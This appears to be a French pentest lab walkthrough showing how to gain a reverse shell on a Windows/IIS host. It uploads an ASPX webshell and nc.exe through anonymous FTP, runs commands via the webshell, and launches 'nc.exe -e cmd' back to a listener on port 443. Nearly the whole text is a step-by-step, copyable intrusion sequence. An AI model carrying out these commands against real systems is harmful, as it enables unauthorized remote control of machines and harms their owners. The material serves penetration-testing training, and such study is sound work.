---
icon: folder-open
---

# FTP - Attaque par reverse shell (webshell)

## **Exploitation - Reverse Shell via FTP**

### **Upload d’une Webshell ASPX**

Nous utilisons une webshell préexistante, **`cmd.aspx`**, provenant de SecLists :

```bash
locate cmd.aspx
cp /usr/share/davtest/backdoors/aspx_cmd.aspx .
```

Ensuite, nous l’importons sur le serveur FTP :

```bash
ftp 10.10.10.5
anonymous
put aspx_cmd.aspx
```

Nous accédons à la webshell via le serveur HTTP et exécutons des commandes, par exemple :

```bash
ipconfig
```

<figure><img src="../../.gitbook/assets/image (2516).png" alt=""><figcaption></figcaption></figure>

### **Upload du binaire `nc.exe` pour un reverse shell**

Nous téléchargeons **`nc.exe`** depuis SecLists :

```bash
locate nc.exe 
cp /usr/share/SecLists/Web-Shells/FuzzDB/nc.exe .
```

Puis, nous l’ajoutons sur le serveur FTP :

```bash
ftp 10.10.10.5
anonymous
put nc.exe
```

À partir de la webshell, nous localisons le fichier **`nc.exe`** sur le serveur cible:

```powershell
dir /s C:\nc.exe
```

### **Mise en place du reverse shell**

<figure><img src="../../.gitbook/assets/image (2517).png" alt=""><figcaption></figcaption></figure>

**Écoute sur le port 443 :**

Nous avons mis en place un listener avec `nc` pour écouter sur le port 443 :

```bash
rlwrap nc -nvlp 443
```

Depuis la machine cible, nous exécutons la commande suivante via la webshell :

```powershell
C:\inetpub\wwwroot\nc.exe -e cmd 10.10.14.26 443
```

<figure><img src="../../.gitbook/assets/image (2518).png" alt=""><figcaption></figcaption></figure>
